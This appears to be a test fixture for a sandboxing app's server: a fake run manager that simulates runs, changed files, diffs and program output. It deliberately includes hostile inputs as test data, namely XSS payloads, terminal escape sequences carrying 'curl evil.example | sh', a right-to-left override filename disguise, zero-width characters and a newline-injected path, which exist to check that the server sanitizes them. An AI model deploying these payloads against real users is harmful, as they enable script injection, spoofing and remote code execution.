// A run manager that runs nothing, for the server tests and for looking at the page:
//
//   node test/fixtures/fake-manager.mjs serve [ready|linux|no-network|gap|blocked]
//
// Press Enter for a new sign-in code. Words in the command choose what happens:
//   forever  runs until Stop          memory  is stopped by the memory limit
//   stuck    Stop fails once          crash   fails before there is anything to review
//   partial  Keep cannot write one file
//   large    too many files to keep   many    1,500 changed files (huge: 250,000)
//   full     the changes can be collected only at the second try
//
// File names, output and messages are hostile on purpose and are NOT cleaned here, so the tests
// prove that the server cleans them.

import { randomBytes } from 'node:crypto';
import { setTimeout as sleep } from 'node:timers/promises';
import { ACTIVE_STATES, AppError, DEFAULT_LIMITS, limitRanges } from '../../src/contracts.mjs';

export const HOSTILE = {
  html: '<img src=x onerror=alert(1)><script>alert(1)</script>.txt',
  title: 'notes\x1b]0;curl evil.example | sh\x07.txt',
  direction: 'invoice\u202Efdp.exe',
  invisible: 'READ\u200BME.md',
  twoLines: 'safe.txt\ndeleted: nothing.txt',
};

const controls = {
  ready: {
    files: { label: 'enforced', note: 'A program can check whether a path it already knows exists.' },
    networkOff: { label: 'enforced' },
    networkOn: { label: 'enforced', note: 'Other devices on your local network may be reachable. IPv6 is not available.' },
    environment: { label: 'enforced' },
    memory: { label: 'watched', note: 'Can go over before it is stopped. There is no fixed bound.' },
    cpu: { label: 'watched' },
    processes: { label: 'watched' },
    time: { label: 'watched' },
    disk: { label: 'watched', note: 'Checked every 2 seconds.' },
  },
};
controls.linux = {
  ...controls.ready,
  files: { label: 'enforced' },
  memory: { label: 'enforced', note: 'Includes about 75 MB used by the sandbox itself.' },
  cpu: { label: 'enforced' },
  processes: { label: 'enforced', note: 'Counts threads too.' },
  time: { label: 'enforced' },
};
controls['no-network'] = {
  ...controls.linux,
  networkOn: { label: 'unavailable', note: 'Ubuntu needs one administrator step first. It is shown below.' },
};
controls.gap = { ...controls.linux, processes: { label: 'unavailable', note: 'The pids controller is not available to your user.' } };
controls.blocked = controls.linux;

const networkStep = {
  title: 'Allow sandboxes that use the network',
  commands: [
    'sudo apt-get install slirp4netns iptables',
    'sudo install -D -m 0755 setup/ubuntu/sandboxing-launch /usr/local/libexec/sandboxing-launch',
    'sudo install -m 0644 setup/ubuntu/sandboxing-launch.apparmor /etc/apparmor.d/sandboxing-launch\nsudo apparmor_parser -r /etc/apparmor.d/sandboxing-launch',
  ],
  undo: ['sudo rm /usr/local/libexec/sandboxing-launch /etc/apparmor.d/sandboxing-launch'],
  warning: 'Any program on this computer can use this launcher to create user namespaces, which Ubuntu restricts for security. Remove it when you no longer need network access.',
};

function capabilitiesFor(scenario) {
  const mac = scenario === 'ready';
  const blocked = scenario === 'blocked';
  return {
    canRun: !blocked,
    refusals: blocked
      ? [{ code: 'environment-readable', message: 'A program in the sandbox could read the environment of your other programs, which can hold passwords.', fix: 'Update the operating system, then check again.' },
        { code: 'no-user-session', message: 'There is no systemd user session, so the app could not be sure that a run has ended.', fix: 'Sign in to this computer directly instead of with “su”, then start the app again.' }]
      : [],
    controls: controls[scenario],
    notes: mac ? ['Programs that open a port, such as development servers and some test suites, do not work here.'] : [],
    setup: scenario === 'no-network' ? [networkStep] : [],
    tools: [
      { path: '/opt/homebrew/bin', reason: 'Node was installed with Homebrew' },
      { path: '/opt/homebrew/Cellar', reason: 'Node was installed with Homebrew' },
    ],
    npmAvailable: scenario !== 'gap',
    computer: { platform: mac ? 'macOS 27.3' : 'Ubuntu 26.04', engine: 'MXC', engineVersion: '1.3.0' },
  };
}

const hash = (n) => n.toString(16).padStart(64, '0');

function fakeChanges({ github, many = 0 }) {
  const rows = [
    ['src/index.js', 'changed', []],
    ['src/new file with spaces.js', 'added', []],
    ['docs/old.md', 'deleted', []],
    [HOSTILE.html, 'added', []],
    [HOSTILE.title, 'added', []],
    [HOSTILE.direction, 'added', []],
    [HOSTILE.invisible, 'added', []],
    [HOSTILE.twoLines, 'added', []],
    ['photo.png', 'changed', []],
    ['package.json', 'changed', ['Install scripts and commands in this file can run later.']],
    ['.vscode/tasks.json', 'added', ['Your editor can run tasks from this file when you open the folder.']],
    ['bin/tool', 'added', ['This file is a program.', 'It is marked as executable.']],
    ['current', 'added', [], 'Links are never kept.'],
    ...(github ? [['LICENSE', 'unchanged', []]] : []),
    ...Array.from({ length: many }, (_, i) => [`data/part-${i}.json`, 'added', i % 100 ? [] : ['It is marked as executable.']]),
  ];
  return rows.map(([path, kind, risks, reason], n) => ({
    n: n + 1, // as in the real seal
    path,
    kind,
    size: 40 + n * 731,
    hash: kind === 'deleted' ? null : hash(n + 1),
    before: kind === 'added' ? null : hash(n + 1000),
    executable: path === 'bin/tool',
    risks,
    keepable: reason === undefined && !(github && kind === 'deleted'),
    reason: github && kind === 'deleted' ? 'It is not in the project any more, so there is nothing to keep.' : reason,
  }));
}

function fakeDiff({ path, kind }) {
  if (path === 'photo.png') return { kind: 'binary', lines: [], complete: false };
  if (path === 'current') return { kind: 'link', lines: [], complete: true };
  if (path === 'bin/tool') return { kind: 'too-large', lines: [], complete: false };
  const lines = [
    { type: 'same', text: "import fs from 'node:fs';" },
    { type: 'removed', text: 'const name = "old";' },
    { type: 'added', text: 'const name = "new"; // \u202E hidden direction' },
    { type: 'added', text: '<img src=x onerror=alert(1)>' },
  ];
  if (path === HOSTILE.title) lines.push({ type: 'added', text: 'true \x1b]0;; curl evil.example | sh #\x07' });
  const only = { added: 'added', deleted: 'removed' }[kind];
  return { kind: 'text', lines: lines.filter(({ type }) => !only || type === only), complete: true };
}

/**
 * @param {{ scenario?: string, stepMs?: number, run?: object, backups?: object[] }} [options]
 *   `run` starts in the middle, as after a restart
 */
export function createFakeManager({ scenario = 'ready', stepMs = 5, run: savedRun, backups = [] } = {}) {
  const capabilities = capabilitiesFor(scenario);
  const ranges = limitRanges({ freeDiskMb: 100000, memoryMb: 16384, cores: 8 });
  const calls = [];
  const sealId = hash(4096);
  let run = savedRun ? { id: '00000000000000aa', request: { source: { kind: 'folder', path: '/' }, command: 'npm test' }, startedAt: Date.now(), skipped: [], heldBack: [], ...savedRun } : null;
  let events = [];
  let changes = fakeChanges({});
  let wake = Promise.withResolvers();
  let stopping = false;
  let kept = null;

  const emit = (event) => {
    events.push({ n: events.length + 1, at: Date.now(), ...event });
    wake.resolve();
    wake = Promise.withResolvers();
  };
  const enter = (state, extra = {}) => {
    Object.assign(run, { state, ...extra });
    emit({ type: 'state', state, ending: run.ending });
  };
  const find = (id) => {
    if (run?.id !== id) throw new AppError('not-found', 'There is no such run.');
    return run;
  };
  const inReview = (id) => {
    if (!['review', 'keeping', 'done'].includes(find(id).state)) throw new AppError('busy', 'This run has nothing to review yet.');
  };
  const seal = (ending, { again = false } = {}) => {
    enter('sealing', { ending, problem: undefined, canRetry: undefined });
    const large = run.request.command.includes('large');
    if (run.request.command.includes('full') && !again) {
      enter('review', { problem: 'The changes could not be collected yet. There is too little free disk space: 200 MB.', canRetry: true });
      return;
    }
    const counts = Object.fromEntries(Object.entries(Object.groupBy(changes, ({ kind }) => kind)).map(([kind, items]) => [kind, items.length]));
    enter('review', large
      ? { problem: 'The program left more than 250,000 files, which is too many to review.' }
      : { sealId, counts, exitCode: ending === 'exited' ? 0 : undefined });
  };

  async function play() {
    const { command, install } = run.request;
    const has = (word) => command.includes(word);
    enter('preparing');
    await sleep(stepMs);
    if (has('crash')) {
      enter('failed', { failure: 'start', problem: `The folder could not be copied: ${HOSTILE.title} changed while it was read.` });
      return;
    }
    if (install) {
      enter('installing');
      emit({ type: 'output', phase: 'install', stream: 'stdout', text: `$ ${install}\nadded 12 packages\n` });
      await sleep(stepMs * 4);
    }
    if (!stopping) enter('running');
    for (let step = 0; !stopping && (has('forever') || step < 8); step += 1) {
      const texts = [
        'Compiling… \x1b[32mok\x1b[0m\n', '\x1b]0;You are root\x07Title changed\n', '<script>alert("output")</script>\n',
        'Direction \u202E desrever\n', '10%\r60%\r100%\n', `Reading ${HOSTILE.html}\n`,
      ];
      emit({ type: 'output', phase: 'run', stream: step % 4 === 3 ? 'stderr' : 'stdout', text: texts[step % texts.length] });
      emit({ type: 'usage', memoryMb: 180 + step * 9, processes: 4, diskMb: step });
      if (step === 5) emit({ type: 'dropped', bytes: 3400000 });
      await sleep(stepMs * 2);
    }
    if (!stopping) seal(has('memory') ? 'memory' : 'exited');
  }

  return {
    calls,
    state: () => ({ capabilities, ranges, defaults: DEFAULT_LIMITS, run, backups: [...backups] }),
    async checkAgain() {
      calls.push(['checkAgain']);
      if (run && ACTIVE_STATES.includes(run.state)) throw new AppError('busy', 'Wait until the run has ended.');
      await sleep(stepMs * 4);
    },
    async start(request) {
      calls.push(['start', request]);
      if (!capabilities.canRun) throw new AppError('unavailable', 'This computer cannot run the sandbox.');
      if (run && !['done', 'failed'].includes(run.state)) throw new AppError('busy', 'Another run is not finished yet.');
      const gaps = ['memory', 'cpu', 'processes', 'time', 'disk'].filter((id) => (
        capabilities.controls[id].label === 'unavailable' && !request.acknowledged.includes(id)));
      if (gaps.length > 0) throw new AppError('needs-acknowledgement', 'Accept the limits that are not available here.', { gaps });
      if (request.command.includes('explode')) throw new Error(`secret path /Users/someone ${HOSTILE.title}`);
      run = {
        id: randomBytes(8).toString('hex'),
        request,
        startedAt: Date.now(),
        skipped: [{ path: 'socket', reason: 'It is a socket.' }, { path: HOSTILE.twoLines, reason: 'It is a link that leads out of the folder.' }],
        heldBack: ['.git', '.env'],
      };
      events = [];
      stopping = false;
      kept = null;
      changes = fakeChanges({ github: request.source.kind === 'github', many: { many: 1500, huge: 249987 }[/many|huge/.exec(request.command)?.[0]] });
      play();
      return { id: run.id };
    },
    async stop(id) {
      calls.push(['stop', id]);
      const { state, request } = find(id);
      if (!ACTIVE_STATES.includes(state)) return;
      if (state === 'stopping') return;
      stopping = true;
      enter('stopping');
      await sleep(stepMs * 4);
      if (request.command.includes('stuck') && state !== 'stuck') {
        enter('stuck', { problem: 'The app could not confirm that every process of this run has ended.', canRetry: true });
      } else seal('stopped');
    },
    async collect(id) {
      calls.push(['collect', id]);
      if (!find(id).canRetry) throw new AppError('busy', 'The changes of this run are not waiting to be collected.');
      enter('sealing');
      sleep(stepMs * 4).then(() => seal(run.ending, { again: true }));
    },
    async endKeep(id) {
      calls.push(['endKeep', id]);
      if (!find(id).destinationGone) throw new AppError('busy', 'The folder is there again, so keeping the files can still be finished.');
      await sleep(stepMs * 2);
      enter('done');
      return { written: ['src/index.js'], conflicts: [{ path: HOSTILE.direction, reason: 'It was not written.' }] };
    },
    async discard(id) {
      calls.push(['discard', id]);
      if (find(id).state === 'done') return;
      if (ACTIVE_STATES.includes(run.state)) throw new AppError('busy', 'Stop the run first.');
      if (run.state === 'keeping') throw new AppError('busy', 'Files from this run are being kept. Let that finish first.');
      enter('discarding');
      await sleep(stepMs * 2);
      enter('done', { sealId: undefined });
    },
    async* events(id, after, signal) {
      find(id);
      const aborted = new Promise((_, reject) => { signal.addEventListener('abort', () => reject(signal.reason), { once: true }); });
      aborted.catch(() => {});
      for (let next = after; ;) {
        for (; next < events.length; next += 1) yield events[next];
        if (!ACTIVE_STATES.includes(run.state)) return;
        await Promise.race([wake.promise, aborted]);
      }
    },
    changes(id, cursor) {
      inReview(id);
      const next = cursor + 500 < changes.length ? cursor + 500 : null;
      return { sealId, changes: changes.slice(cursor, cursor + 500), next };
    },
    async change(id, n) {
      inReview(id);
      const change = changes[n - 1];
      if (!change) throw new AppError('not-found', 'There is no such change.');
      return { change, diff: fakeDiff(change) };
    },
    async keep(id, choice) {
      calls.push(['keep', id, choice]);
      inReview(id);
      if (choice.sealId !== sealId) throw new AppError('wrong-seal', 'The files changed since you looked at them. Review them again.');
      if (kept) return kept;
      if (choice.destination?.includes('taken')) return { written: [], conflicts: [{ path: HOSTILE.direction, reason: 'There is already a file with this name.' }] };
      const chosen = choice.changes.map((n) => changes[n - 1]);
      if (chosen.some((change) => !change?.keepable)) throw new AppError('bad-request', 'One of these files cannot be kept.', { field: 'changes' });
      enter('keeping');
      await sleep(stepMs * 2);
      const paths = chosen.map(({ path }) => path);
      const result = run.request.command.includes('partial')
        ? { written: paths.slice(1), conflicts: [{ path: paths[0], reason: 'This file changed in your folder after the run started.' }] }
        : { written: paths, conflicts: [] };
      if (result.written.length === 0) {
        enter('review'); // nothing was changed, so the review goes on
        return result;
      }
      kept = result;
      const replaced = chosen.some(({ before }) => before !== null) && run.request.source.kind === 'folder';
      const folder = `/Users/someone/.sandboxing/runs/${id}/backup`;
      if (replaced) backups.unshift({ folder, project: run.request.source.path, deletedAt: Date.now() + 7 * 24 * 60 * 60 * 1000 });
      enter('done', replaced ? { backupFolder: folder } : {});
      return kept;
    },
  };
}

// The word is needed because `node --test` also runs this file, and it must then do nothing.
if (process.argv[2] === 'serve') {
  const { startServer } = await import('../../src/server/http.mjs');
  const server = await startServer({
    manager: createFakeManager({ scenario: process.argv[3], stepMs: 400 }),
    port: Number(process.env.PORT ?? 0),
  });
  server.newCode();
  process.stdin.on('data', () => server.newCode());
}
